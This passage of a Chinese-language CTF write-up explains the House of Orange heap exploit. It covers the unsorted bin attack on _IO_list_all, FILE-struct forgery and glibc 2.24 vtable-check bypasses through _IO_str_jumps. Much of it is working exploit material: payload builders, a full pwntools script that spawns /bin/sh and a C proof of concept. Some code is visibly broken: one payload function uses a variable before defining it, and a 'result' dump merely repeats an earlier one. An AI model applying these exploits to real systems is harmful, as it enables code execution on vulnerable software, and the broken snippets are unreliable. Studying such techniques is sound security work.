如果我们能伪造上述的file struck ，那么就能get shell，伪造的前提，我们得能控制 _IO_list_all .此时我们在unsorted bin 和 堆溢出的条件下，是能利用 unsortbin attack ，向 _IO_list_all 写入一个指针。

`unsortbin attack`是怎么一回事呢，其实就是在`malloc`的过程中，`unsortbin`会从链表上卸下来（只要分配的大小不是`fastchunk`大小）

```c
/* remove from unsorted list */
if (__glibc_unlikely (bck->fd != victim))
  malloc_printerr ("malloc(): corrupted unsorted chunks 3");
unsorted_chunks (av)->bk = bck;
bck->fd = unsorted_chunks (av);
```

如上代码所示，就是会把`bk+0x10`的地方写入本unsort_bin的地址，

当 fake 了 unsoted bin 的 bk的时候，再一次malloc 时候，在_ini_malloc 即可完成 unsortbin attack。

```bash
gdb-peda$
[----------------------------------registers-----------------------------------]
RAX: 0x7fffffffe59f --> 0xa00 ('')
RBX: 0x2aaaab097b20 --> 0x100000001
RCX: 0x7c ('|')
RDX: 0x2aaaab097b28 --> 0x0
RSI: 0x60 ('`')
RDI: 0x7fffffffe5a0 --> 0xa ('\n')
RBP: 0x20 (' ')
RSP: 0x7fffffffe520 --> 0x2
RIP: 0x2aaaaad54e10 (<_int_malloc+656>:	mov    QWORD PTR [r15+0x10],r12)
R8 : 0x0
R9 : 0x1999999999999999
R10: 0x0
R11: 0x2aaaaae4a5e0 --> 0x2000200020002
R12: 0x2aaaab097b78 --> 0x55555577a010 --> 0x0
R13: 0x555555758570 --> 0x68732f6e69622f ('/bin/sh')
R14: 0x2710
R15: 0x2aaaab098510 --> 0x0
EFLAGS: 0x287 (CARRY PARITY adjust zero SIGN trap INTERRUPT direction overflow)
[-------------------------------------code-------------------------------------]
   0x2aaaaad54e03 <_int_malloc+643>:	je     0x2aaaaad54fa0 <_int_malloc+1056>
   0x2aaaaad54e09 <_int_malloc+649>:	cmp    rbp,rsi
   0x2aaaaad54e0c <_int_malloc+652>:	mov    QWORD PTR [rbx+0x70],r15
=> 0x2aaaaad54e10 <_int_malloc+656>:	mov    QWORD PTR [r15+0x10],r12
   0x2aaaaad54e14 <_int_malloc+660>:	je     0x2aaaaad552c8 <_int_malloc+1864>
   0x2aaaaad54e1a <_int_malloc+666>:	cmp    rsi,0x3ff
   0x2aaaaad54e21 <_int_malloc+673>:	jbe    0x2aaaaad54d80 <_int_malloc+512>
   0x2aaaaad54e27 <_int_malloc+679>:	mov    rax,rsi
[------------------------------------stack-------------------------------------]
0000| 0x7fffffffe520 --> 0x2
0008| 0x7fffffffe528 --> 0x10
0016| 0x7fffffffe530 --> 0x7fffffffe5a0 --> 0xa ('\n')
0024| 0x7fffffffe538 --> 0x7fffffffe740 --> 0x1
0032| 0x7fffffffe540 --> 0x0
0040| 0x7fffffffe548 --> 0x0
0048| 0x7fffffffe550 --> 0xffff800000001a61
0056| 0x7fffffffe558 --> 0x7fffffffe59f --> 0xa00 ('')
[------------------------------------------------------------------------------]
Legend: code, data, rodata, value
3516	in malloc.c
1: _IO_list_all = (struct _IO_FILE_plus *) 0x2aaaab098540 <_IO_2_1_stderr_>
```

此时，`mov QWORD PTR [r15+0x10],r12`

`R12: 0x2aaaab097b78 --> 0x55555577a010 --> 0x0` ,`R15: 0x2aaaab098510 --> 0x0`

```bash
gdb-peda$ p _IO_list_all
$11 = (struct _IO_FILE_plus *) 0x2aaaab097b78 <main_arena+88>
```

_IO_list_all 被 修改成 0x2aaaab097b78 addr 。

此时 _IO_list_all —> main_arean 。另外一个问题来了，我们虽然控制了 _IO_list_all ,但是无法修改main_arean 的值。

我们注意到，此时 main_arean 被当做 file struct ，则应有如下结构。

```c
struct _IO_FILE {
  int _flags;       /* High-order word is _IO_MAGIC; rest is flags. */
#define _IO_file_flags _flags
  /* The following pointers correspond to the C++ streambuf protocol. */
  /* Note:  Tk uses the _IO_read_ptr and _IO_read_end fields directly. */
  char* _IO_read_ptr;   /* Current read pointer */
  char* _IO_read_end;   /* End of get area. */
  char* _IO_read_base;  /* Start of putback+get area. */
  char* _IO_write_base; /* Start of put area. */
  char* _IO_write_ptr;  /* Current put pointer. */
  char* _IO_write_end;  /* End of put area. */
  char* _IO_buf_base;   /* Start of reserve area. */
  char* _IO_buf_end;    /* End of reserve area. */
  /* The following fields are used to support backing up and undo. */
  char *_IO_save_base; /* Pointer to start of non-current get area. */
  char *_IO_backup_base;  /* Pointer to first valid character of backup area */
  char *_IO_save_end; /* Pointer to end of non-current get area. */
  struct _IO_marker *_markers;
  struct _IO_FILE *_chain;
  int _fileno;//这个就是linux内核中文件描述符fd
#if 0
  int _blksize;
#else
  int _flags2;
#endif
  _IO_off_t _old_offset; /* This used to be _offset but it's too small.  */
#define __HAVE_COLUMN /* temporary */
  /* 1+column number of pbase(); 0 is unknown. */
  unsigned short _cur_column;
  signed char _vtable_offset;
  char _shortbuf[1];
  /*  char* _save_gptr;  char* _save_egptr; */
  _IO_lock_t *_lock;
#ifdef _IO_USE_OLD_IO_FILE
};
struct _IO_FILE_plus
{
  _IO_FILE file;
  const struct _IO_jump_t *vtable;//IO函数跳转表
};
```

我们注意到，这里 `struct _IO_FILE *_chain;`

_IO_File 是个文件结构体，`_chain` 指向了下一个结构体，如果我们能控制 chain 指向 heap buffer ，我们就能构造一个完整的file struct ，那么此刻要解决的问题就是如何控制 chain 指向 heap buufer 呢？

我们此刻知道， chain 在 file struct的offset 为0x68

```bash
gdb-peda$ p &((struct _IO_FILE*)0)->_chain
$13 = (struct _IO_FILE **) 0x68
```

Unsortbin 位于bin[1] 后面的的62个bin 均为 smallbin

small bins 中每个 chunk 的大小与其所在的 bin 的 index 的关系为：chunk_size = 2 * SIZE_SZ *index，具体如下

| 下标 | SIZE_SZ=4（32 位） | SIZE_SZ=8（64 位） |
| --- | --- | --- |
| 2 | 16 | 32 |
| 3 | 24 | 48 |
| 4 | 32 | 64 |
| 5 | 40 | 80 |
| x | 2*4*x | 2*8*x |
| 63 | 504 | 1008 |

此时 offset = 0x68 在 bin[4]

`fp->_chain = fp+0x68 = unsorted_bin + 0x68`

`bins[2-6]`都是`smallbins`的范围，大小为0x20,0x30,0x40,0x50,0x60。所以为了让`fp`指向我们指定的位置，就需要让`bins[6]`即0x60的`smallbin`是我们控制的。
那么现在`unsorted bin`中存在唯一的`chunk`为`top`，我们将它的大小改为`0x61`（因为`unsorted bin`中必然是空闲的，所以其前一个必然在使用中），那么当其加入`smallbin`中就会加入到`bins[6]`，这样就能实现`fp=top`也就是我们控制的位置了。

```bash
gdb-peda$ heapinfo
(0x20)     fastbin[0]: 0x0
(0x30)     fastbin[1]: 0x0
(0x40)     fastbin[2]: 0x0
(0x50)     fastbin[3]: 0x0
(0x60)     fastbin[4]: 0x0
(0x70)     fastbin[5]: 0x0
(0x80)     fastbin[6]: 0x0
(0x90)     fastbin[7]: 0x0
(0xa0)     fastbin[8]: 0x0
(0xb0)     fastbin[9]: 0x0
                  top: 0x55555577a010 (size : 0x20ff0)
       last_remainder: 0x555555758570 (size : 0x60)
            unsortbin: 0x555555758570 (size : 0x60)
(0x060)  smallbin[ 4]: 0x555555758570 (overlap chunk with 0x555555758570(freed) )
gdb-peda$
```

此时

fp—> chain—> 0x555555758570

如下：

```c
gdb-peda$ fp 0x2aaaab097b78
$18 = {
  file = {
    _flags = 0x5577a010,
    _IO_read_ptr = 0x555555758570 "/bin/sh",
    _IO_read_end = 0x555555758570 "/bin/sh",
    _IO_read_base = 0x2aaaab098510 "",
    _IO_write_base = 0x2aaaab097b88 <main_arena+104> "p\205uUUU",
    _IO_write_ptr = 0x2aaaab097b88 <main_arena+104> "p\205uUUU",
    _IO_write_end = 0x2aaaab097b98 <main_arena+120> "\210{\t\253\252*",
    _IO_buf_base = 0x2aaaab097b98 <main_arena+120> "\210{\t\253\252*",
    _IO_buf_end = 0x2aaaab097ba8 <main_arena+136> "\230{\t\253\252*",
    _IO_save_base = 0x2aaaab097ba8 <main_arena+136> "\230{\t\253\252*",
    _IO_backup_base = 0x2aaaab097bb8 <main_arena+152> "\250{\t\253\252*",
    _IO_save_end = 0x2aaaab097bb8 <main_arena+152> "\250{\t\253\252*",
    _markers = 0x555555758570,
    _chain = 0x555555758570,
    _fileno = 0xab097bd8,
    _flags2 = 0x2aaa,
    _old_offset = 0x2aaaab097bd8,
    _cur_column = 0x7be8,
    _vtable_offset = 0x9,
    _shortbuf = "\253",
    _lock = 0x2aaaab097be8 <main_arena+200>,
    _offset = 0x2aaaab097bf8,
    _codecvt = 0x2aaaab097bf8 <main_arena+216>,
    _wide_data = 0x2aaaab097c08 <main_arena+232>,
    _freeres_list = 0x2aaaab097c08 <main_arena+232>,
    _freeres_buf = 0x2aaaab097c18 <main_arena+248>,
    __pad5 = 0x2aaaab097c18,
    _mode = 0xab097c28,
    _unused2 = "\252*\000\000(|\t\253\252*\000\000\070|\t\253\252*\000"
  },
  vtable = 0x2aaaab097c38 <main_arena+280>
}
gdb-peda$ fp 0x555555758570
$19 = {
  file = {
    _flags = 0x6e69622f,
    _IO_read_ptr = 0x61 <error: Cannot access memory at address 0x61>,
    _IO_read_end = 0x2aaaab097bc8 <main_arena+168> "\270{\t\253\252*",
    _IO_read_base = 0x2aaaab097bc8 <main_arena+168> "\270{\t\253\252*",
    _IO_write_base = 0x0,
    _IO_write_ptr = 0x1 <error: Cannot access memory at address 0x1>,
    _IO_write_end = 0x0,
    _IO_buf_base = 0x0,
    _IO_buf_end = 0x0,
    _IO_save_base = 0x0,
    _IO_backup_base = 0x0,
    _IO_save_end = 0x0,
    _markers = 0x0,
    _chain = 0x0,
    _fileno = 0x0,
    _flags2 = 0x0,
    _old_offset = 0x2aaaaad18390,
    _cur_column = 0x0,
    _vtable_offset = 0x0,
    _shortbuf = "",
    _lock = 0x0,
    _offset = 0x0,
    _codecvt = 0x0,
    _wide_data = 0x555555758600,
    _freeres_list = 0x2,
    _freeres_buf = 0x3,
    __pad5 = 0x0,
    _mode = 0xffffffff,
    _unused2 = "\377\377\377\377", '\000' <repeats 15 times>
  },
  vtable = 0x5555557585d0
}
```

最后，我们还需要一些条件的bypass

```c
while (fp != NULL)
{
…
    fp = fp->_chain;
    ...
          if (((fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base)
#if defined _LIBC || defined _GLIBCPP_USE_WCHAR_T
       || (_IO_vtable_offset (fp) == 0
           && fp->_mode > 0 && (fp->_wide_data->_IO_write_ptr
                    > fp->_wide_data->_IO_write_base))
#endif
       )
      && _IO_OVERFLOW (fp, EOF) == EOF)
```

条件总结如下：

```bash
1.fp->_mode <= 0
2.fp->_IO_write_ptr > fp->_IO_write_base
或
1._IO_vtable_offset (fp) == 0
2.fp->_mode > 0
3.fp->_wide_data->_IO_write_ptr > fp->_wide_data->_IO_write_base
```

这里可以选择第一种构造条件简单的进行构造

```python
def house_of_orange(head_addr, system_addr, io_list_all):
    payload = b'/bin/sh\x00'
    payload = payload + p64(97) + p64(0) + p64(io_list_all - 16)
    payload = payload + p64(0) + p64(1) + p64(0) * 9 + p64(system_addr) + p64(0
        ) * 4
    payload = payload + p64(head_addr + 18 * 8) + p64(2) + p64(3) + p64(0
        ) + p64(18446744073709551615) + p64(0) * 2 + p64(head_addr + 12 * 8)
    return payload
```

构造结果如下：

```c
gdb-peda$ fp 0x555555758570
$20 = {
  file = {
    _flags = 0x6e69622f,
    _IO_read_ptr = 0x61 <error: Cannot access memory at address 0x61>,
    _IO_read_end = 0x2aaaab097bc8 <main_arena+168> "\270{\t\253\252*",
    _IO_read_base = 0x2aaaab097bc8 <main_arena+168> "\270{\t\253\252*",
    _IO_write_base = 0x0,
    _IO_write_ptr = 0x1 <error: Cannot access memory at address 0x1>,
    _IO_write_end = 0x0,
    _IO_buf_base = 0x0,
    _IO_buf_end = 0x0,
    _IO_save_base = 0x0,
    _IO_backup_base = 0x0,
    _IO_save_end = 0x0,
    _markers = 0x0,
    _chain = 0x0,
    _fileno = 0x0,
    _flags2 = 0x0,
    _old_offset = 0x2aaaaad18390,
    _cur_column = 0x0,
    _vtable_offset = 0x0,
    _shortbuf = "",
    _lock = 0x0,
    _offset = 0x0,
    _codecvt = 0x0,
    _wide_data = 0x555555758600,
    _freeres_list = 0x2,
    _freeres_buf = 0x3,
    __pad5 = 0x0,
    _mode = 0xffffffff,
    _unused2 = "\377\377\377\377", '\000' <repeats 15 times>
  },
  vtable = 0x5555557585d0
}
```

### exploit

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *
from swpwn import *
binary = './houseoforange'
elf = ELF(binary)
libc = elf.libc

io = process(binary, aslr = 0)
context.log_level = 'debug'
context.arch = elf.arch
context.terminal = ["python", "notiterm.py","-t","iterm","-e"]

myu64 = lambda x: u64(x.ljust(8, '\0'))
ub_offset = 0x3c4b30

def house_of_orange(head_addr, system_addr, io_list_all):
    payload = b'/bin/sh\x00'
    payload = payload + p64(97) + p64(0) + p64(io_list_all - 16)
    payload = payload + p64(0) + p64(1) + p64(0) * 9 + p64(system_addr) + p64(0
        ) * 4
    payload = payload + p64(head_addr + 18 * 8) + p64(2) + p64(3) + p64(0
        ) + p64(18446744073709551615) + p64(0) * 2 + p64(head_addr + 12 * 8)
    return payload

def menu(idx):
    io.recvuntil(': ')
    io.sendline(str(idx))

def see():
    menu(2)

def build(nm, length, pz, color):
    menu(1)
    io.recvuntil(":")
    io.sendline(str(length))
    io.recvuntil(":")
    io.sendline(nm)
    io.recvuntil(":")
    io.sendline(str(pz))
    io.recvuntil(":")
    io.sendline(str(color))

def upgrade(nm, length, pz, color):
    menu(3)
    io.recvuntil(":")
    io.sendline(str(length))
    io.recvuntil(":")
    io.send(nm)
    io.recvuntil(":")
    io.sendline(str(pz))
    io.recvuntil(":")
    io.sendline(str(color))
breakpoint = [0x01415,0x13FD]

gdb.attach(io,"""
break *0x555555554000+0x01415
break *0x555555554000+0x13FD
    """)

pause()
build('0' * 8, 0x90, 1, 1)

pay = 'c' * 0x90
pay += p64(0) + p64(0x21)
pay += p32(0) + p32(0x20) + p64(0)
pay += p64(0) + p64(0xf21)
# overwrite the top chunk
pause()
upgrade(pay, len(pay), 1, 1)

# trigger _int_free()
build('1', 0x1000, 1, 1)

# build a large chunk
build('2', 0x400, 1, 1)

see()
io.recvuntil(": ")

libc_addr = myu64(io.recvn(6)) & ~(0x1000 - 1)
log.info("\033[33m" + hex(libc_addr) + "\033[0m")
libc.address = libc_addr - 0x3bd000
log.info("\033[33m" + hex(libc.address) + "\033[0m")

# leak heap with fd_nextsize, bk_nextsize
upgrade('2' * 0x10, 0x400, 1, 1)

see()
io.recvuntil("2" * 0x10)
heap_addr = myu64(io.recvn(6)) - 0x140
log.info("\033[33m" + hex(heap_addr) + "\033[0m")

# gdb.attach(io,'''
#     break *0x555555554000+0x13FD
#     break *0x555555554000+0x01415
#     ''')

# unsorted bin attack
pay = 'a' * 0x400
pay += p64(0) + p64(0x21)
pay += p32(0x1f) + p32(0x1) + p64(0)

stream = house_of_orange(0x555555758570,libc.symbols['system'],libc.symbols['_IO_list_all'])

# stream = '/bin/sh\0' + p64(0x61)
# stream += p64(0) + p64(libc.symbols['_IO_list_all'] - 0x10)

# stream = stream.ljust(0xa0, '\0')
# ## fp->_wide_data->_IO_write_ptr > fp->_wide_data->_IO_write_base
# stream += p64(heap_addr + 0x610)
# stream = stream.ljust(0xc0, '\0')
# stream += p64(1)

# pay += stream
# pay += p64(0) * 2
# ## vtable
# pay += p64(heap_addr + 0x668)
# pay += p64(0) * 6
# pay += p64(libc.symbols['system'])

pay += stream

pause()

upgrade(pay, 0x800, 1, 1)

pause()

io.recvuntil(":")
pause()
io.sendline('1')

io.interactive()
```

## 0x03 houseoforange (glibc 2.24 bypass)

在 glibc 2.24 中新增了对 vtable 的check。

```c
/* Check if unknown vtable pointers are permitted; otherwise,
   terminate the process.  */
void _IO_vtable_check (void) attribute_hidden;
/* Perform vtable pointer validation.  If validation fails, terminate
   the process.  */
static inline const struct _IO_jump_t *
IO_validate_vtable (const struct _IO_jump_t *vtable)
{
  /* Fast path: The vtable pointer is within the __libc_IO_vtables
     section.  */
  uintptr_t section_length = __stop___libc_IO_vtables - __start___libc_IO_vtables;
  uintptr_t ptr = (uintptr_t) vtable;
  uintptr_t offset = ptr - (uintptr_t) __start___libc_IO_vtables;
  if (__glibc_unlikely (offset >= section_length))
    /* The vtable pointer is not in the expected section.  Use the
       slow path, which will terminate the process if necessary.  */
    _IO_vtable_check ();
  return vtable;
}
```

首先，计算 `section_length = __stop___libc_IO_vtables - __start___libc_IO_vtables;`，紧接着会判断 vtable - __start___libc_IO_vtables 的 offset ，如果这个 offset 大于 section_length ,即大于 `__stop___libc_IO_vtables - __start___libc_IO_vtables` 那么就会调用 `_IO_vtable_check()` 这个函数。

```c
void attribute_hidden
_IO_vtable_check (void)
{
#ifdef SHARED
  /* Honor the compatibility flag.  */
  void (*flag) (void) = atomic_load_relaxed (&IO_accept_foreign_vtables);
#ifdef PTR_DEMANGLE
  PTR_DEMANGLE (flag);
#endif
  if (flag == &_IO_vtable_check)
    return;
  /* In case this libc copy is in a non-default namespace, we always
     need to accept foreign vtables because there is always a
     possibility that FILE * objects are passed across the linking
     boundary.  */
  {
    Dl_info di;
    struct link_map *l;
    if (!rtld_active ()
        || (_dl_addr (_IO_vtable_check, &di, &l, NULL) != 0
            && l->l_ns != LM_ID_BASE))
      return;
  }
#else /* !SHARED */
  /* We cannot perform vtable validation in the static dlopen case
     because FILE * handles might be passed back and forth across the
     boundary.  Therefore, we disable checking in this case.  */
  if (__dlopen != NULL)
    return;
#endif
  __libc_fatal ("Fatal error: glibc detected an invalid stdio handle\n");
}
```

两段 check：

[![](./images/07.webp)](https://sw-blog.oss-cn-hongkong.aliyuncs.com/img/2024-02-28-1da6fe6aac1d5307475c7d14d5bc72b5-e1e753.png)

这里，angelboy 提出来了两种bypass 方法

- overwrite IO_accept_foreign_vtables

  由于有 PTR_DEMANGLE(flag) 的存在，很难bypass
- overwrite _dl_open_hook

  这是一个不错的选项，但是如果我们能覆盖 `_dl_open_hook` 意味着，我们能控制其他更好的内容。

此时就把视角转移到了  `_IO_FILE` 结构体上

```c
struct _IO_FILE {
  int _flags;       /* High-order word is _IO_MAGIC; rest is flags. */
  /* The following pointers correspond to the C++ streambuf protocol. */
  /* Note:  Tk uses the _IO_read_ptr and _IO_read_end fields directly. */
  char* _IO_read_ptr;   /* Current read pointer */
  char* _IO_read_end;   /* End of get area. */
  char* _IO_read_base;  /* Start of putback+get area. */
  char* _IO_write_base; /* Start of put area. */
  char* _IO_write_ptr;  /* Current put pointer. */
  char* _IO_write_end;  /* End of put area. */
  char* _IO_buf_base;   /* Start of reserve area. */
  char* _IO_buf_end;    /* End of reserve area. */
  /* The following fields are used to support backing up and undo. */
  char *_IO_save_base; /* Pointer to start of non-current get area. */
  char *_IO_backup_base;  /* Pointer to first valid character of backup area */
  char *_IO_save_end; /* Pointer to end of non-current get area. */

  struct _IO_marker *_markers;

  struct _IO_FILE *_chain;

  int _fileno;
  int _flags2;
  _IO_off_t _old_offset; /* This used to be _offset but it's too small.  */
};
```

因为进程中包含了系统默认的三个文件流 stdin\stdout\stderr，因此这种方式可以不需要进程中存在文件操作，通过 scanf\printf 一样可以进行利用。

在_IO_FILE 中_IO_buf_base 表示操作的起始地址，_IO_buf_end 表示结束地址，通过控制这两个数据可以实现控制读写的操作。这种方法，留到下一个小个地方写，这里要写的是另外一种方法

或者将视角移到了其他的 vtable 中，在 libc 中不仅仅有 `_IO_file_jumps` 这么一个 vtable ，还有`_IO_str_jumps` ，其虚表结构如下：

```c
const struct _IO_jump_t _IO_str_jumps libio_vtable =
{
  JUMP_INIT_DUMMY,
  JUMP_INIT(finish, _IO_str_finish),
  JUMP_INIT(overflow, _IO_str_overflow),
  JUMP_INIT(underflow, _IO_str_underflow),
  JUMP_INIT(uflow, _IO_default_uflow),
  JUMP_INIT(pbackfail, _IO_str_pbackfail),
  JUMP_INIT(xsputn, _IO_default_xsputn),
  JUMP_INIT(xsgetn, _IO_default_xsgetn),
  JUMP_INIT(seekoff, _IO_str_seekoff),
  JUMP_INIT(seekpos, _IO_default_seekpos),
  JUMP_INIT(setbuf, _IO_default_setbuf),
  JUMP_INIT(sync, _IO_default_sync),
  JUMP_INIT(doallocate, _IO_default_doallocate),
  JUMP_INIT(read, _IO_default_read),
  JUMP_INIT(write, _IO_default_write),
  JUMP_INIT(seek, _IO_default_seek),
  JUMP_INIT(close, _IO_default_close),
  JUMP_INIT(stat, _IO_default_stat),
  JUMP_INIT(showmanyc, _IO_default_showmanyc),
  JUMP_INIT(imbue, _IO_default_imbue)
};
```

以 `_IO_str_overflow` 为例：当我们将文件指针的`vtable`设置为`_IO_str_jumps`

### _IO_str_jumps -> overflow

```c
int
_IO_str_overflow (_IO_FILE *fp, int c)
{
  int flush_only = c == EOF;
  _IO_size_t pos;
  if (fp->_flags & _IO_NO_WRITES) // must bypass
      return flush_only ? 0 : EOF;
  if ((fp->_flags & _IO_TIED_PUT_GET) && !(fp->_flags & _IO_CURRENTLY_PUTTING))
    {
      fp->_flags |= _IO_CURRENTLY_PUTTING;
      fp->_IO_write_ptr = fp->_IO_read_ptr;
      fp->_IO_read_ptr = fp->_IO_read_end;
    }
  pos = fp->_IO_write_ptr - fp->_IO_write_base;
  if (pos >= (_IO_size_t) (_IO_blen (fp) + flush_only)) // should enter here
    {
      if (fp->_flags & _IO_USER_BUF) /* not allowed to enlarge */ // must bypass
	return EOF;
      else
	{
	  char *new_buf;
	  char *old_buf = fp->_IO_buf_base;
	  size_t old_blen = _IO_blen (fp);
	  _IO_size_t new_size = 2 * old_blen + 100;
	  if (new_size < old_blen) // pass 一般check 为真
	    return EOF;
	  new_buf
	    = (char *) (*((_IO_strfile *) fp)->_s._allocate_buffer) (new_size);
	  if (new_buf == NULL)
	    {
	      /*	  __ferror(fp) = 1; */
	      return EOF;
	    }
	  if (old_buf)
	    {
	      memcpy (new_buf, old_buf, old_blen);
	      (*((_IO_strfile *) fp)->_s._free_buffer) (old_buf);
	      /* Make sure _IO_setb won't try to delete _IO_buf_base. */
	      fp->_IO_buf_base = NULL;
	    }
	  memset (new_buf + old_blen, '\0', new_size - old_blen);

	  _IO_setb (fp, new_buf, new_buf + new_size, 1);
	  fp->_IO_read_base = new_buf + (fp->_IO_read_base - old_buf);
	  fp->_IO_read_ptr = new_buf + (fp->_IO_read_ptr - old_buf);
	  fp->_IO_read_end = new_buf + (fp->_IO_read_end - old_buf);
	  fp->_IO_write_ptr = new_buf + (fp->_IO_write_ptr - old_buf);

	  fp->_IO_write_base = new_buf;
	  fp->_IO_write_end = fp->_IO_buf_end;
	}
    }

  if (!flush_only)
    *fp->_IO_write_ptr++ = (unsigned char) c;
  if (fp->_IO_write_ptr > fp->_IO_read_end)
    fp->_IO_read_end = fp->_IO_write_ptr;
  return c;
}
```

利用以下代码来劫持程序流程

```c
new_buf
  = (char *) (*((_IO_strfile *) fp)->_s._allocate_buffer) (new_size);
```

在 `_IO_str_overflow` ，有几个条件需要满足

- fp->_flags & _IO_NO_WRITES为假
- (pos = fp->_IO_write_ptr - fp->_IO_write_base) >= ((fp->_IO_buf_end - fp->_IO_buf_base) + flush_only(1))
- fp->_flags & _IO_USER_BUF(0x01)为假
- 2*(fp->_IO_buf_end - fp->_IO_buf_base) + 100 不能为负数
- new_size = 2 * (fp->_IO_buf_end - fp->_IO_buf_base) + 100; 应当指向/bin/sh字符串对应的地址
- fp+0xe0指向system地址

总结bypass如下：

```
_flags = 0
_IO_write_base = 0
_IO_write_ptr = (binsh_in_libc_addr -100) / 2 +1
_IO_buf_end = (binsh_in_libc_addr -100) / 2

_freeres_list = 0x2
_freeres_buf = 0x3
_mode = -1

vtable = _IO_str_jumps - 0x18
```

关键paylaod 如下：

```
def VtableCheckBypass(vtable_addr, system_addr, binsh_addr, io_list_all_addr):
	payload = p64(0) + p64(0x61) + p64(0) + p64(io_list_all_addr - 0x10)
	payload += p64(0) + p64((binsh_addr - 100) / 2 + 1) + p64(0) + p64(0) + p64((binsh_addr - 100) / 2) + p64(0) * 6 + p64(0) + p64(0) * 4
	payload += p64(0) + p64(2) + p64(3) + p64(0) + p64(0xffffffffffffffff) + p64(0) * 2 + p64(vtable_addr - 0x18) + p64(system_addr)
	return payload
```

### _IO_str_jumps -> finish

原理与上面的 _IO_str_jumps -> overflow 类似

```c
void
_IO_str_finish (_IO_FILE *fp, int dummy)
{
  if (fp->_IO_buf_base && !(fp->_flags & _IO_USER_BUF))
    (((_IO_strfile *) fp)->_s._free_buffer) (fp->_IO_buf_base);  //[fp+0xe8]
  fp->_IO_buf_base = NULL;

  _IO_default_finish (fp, 0);
}
```

条件：

1. _IO_buf_base不为空
2. _flags & _IO_USER_BUF(0x01) 为假

构造如下：

```bash
_flags = (binsh_in_libc + 0x10) & ~1
_IO_buf_base = binsh_addr

_freeres_list = 0x2
_freeres_buf = 0x3
_mode = -1
vtable = _IO_str_finish - 0x18
fp+0xe8 -> system_addr
```

#### 示例

修改了 how2heap 的 houseoforange 代码，可以自己动手调试一下。

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
int winner ( char *ptr);
int main()
{
    char *p1, *p2;
    size_t io_list_all, *top;
    // unsorted bin attack
    p1 = malloc(0x400-16);
    top = (size_t *) ( (char *) p1 + 0x400 - 16);
    top[1] = 0xc01;
    p2 = malloc(0x1000);
    io_list_all = top[2] + 0x9a8;
    top[3] = io_list_all - 0x10;
    // _IO_str_finish conditions
    char binsh_in_libc[] = "/bin/sh\x00"; // we can found "/bin/sh" in libc, here i create it in stack

    top[0] = ((size_t) &binsh_in_libc + 0x10) & ~1;
    top[7] = ((size_t)&binsh_in_libc); // buf_base

    // house_of_orange conditions
    top[1] = 0x61;
    top[5] = 0x1 ; //_IO_write_ptr
    top[20] = (size_t) &top[18];
    top[21] = 2;
    top[22] = 3;
    top[24] = -1;
    top[27] = (size_t) stdin - 0x33f0 - 0x18;
    top[29] = (size_t) &winner;
  	top[30] = (size_t) &top[30];

    malloc(10);
    return 0;
}
int winner(char *ptr)
{
    system(ptr);
    return 0;
}
```

关键payload 如下：

```python
def VtableCheckBypass_2(vtable_addr,heap_addr,system_addr,binsh_addr,io_list_all_addr):
    """
    _IO_str_finish conditions

    houseoforange glibc.2.24 bypass vtablecheck

    vtable_addr is _IO_str_finish addr (libc 2.24: 0x3BE050)

    """
    payload += p64((binsh_addr+0x10) & ~1) + p64(0x61)
    payload += p64(0) + p64(io_list_all_addr-0x10)
    payload += p64(0) + p64(1)
    payload += p64(0) + p64(binsh_addr)
    payload += p64(0) * 12
    payload += p64(0) + p64(0) + p64(0) + p64(0) + p64(0)
    payload += p64(0) * 2
    payload += p64(vtable_addr-0x18)
    payload = payload.ljust(0xe8,'\x00') + p64(system_addr)
    payload += p64(payload+0x660)

    return payload
```

## 0x04 缓冲区以及`fileno`的利用

在 0x03 提到了 `_IO_FILE` 结构体上

```c
struct _IO_FILE {
  int _flags;       /* High-order word is _IO_MAGIC; rest is flags. */
  /* The following pointers correspond to the C++ streambuf protocol. */
  /* Note:  Tk uses the _IO_read_ptr and _IO_read_end fields directly. */
  char* _IO_read_ptr;   /* Current read pointer */
  char* _IO_read_end;   /* End of get area. */
  char* _IO_read_base;  /* Start of putback+get area. */
  char* _IO_write_base; /* Start of put area. */
  char* _IO_write_ptr;  /* Current put pointer. */
  char* _IO_write_end;  /* End of put area. */
  char* _IO_buf_base;   /* Start of reserve area. */
  char* _IO_buf_end;    /* End of reserve area. */
  /* The following fields are used to support backing up and undo. */
  char *_IO_save_base; /* Pointer to start of non-current get area. */
  char *_IO_backup_base;  /* Pointer to first valid character of backup area */
  char *_IO_save_end; /* Pointer to end of non-current get area. */

  struct _IO_marker *_markers;

  struct _IO_FILE *_chain;

  int _fileno;
  int _flags2;
  _IO_off_t _old_offset; /* This used to be _offset but it's too small.  */
};
```

因为进程中包含了系统默认的三个文件流 stdin\stdout\stderr，因此这种方式可以不需要进程中存在文件操作，通过 scanf\printf 一样可以进行利用。

EOFCHECKSUM_OK
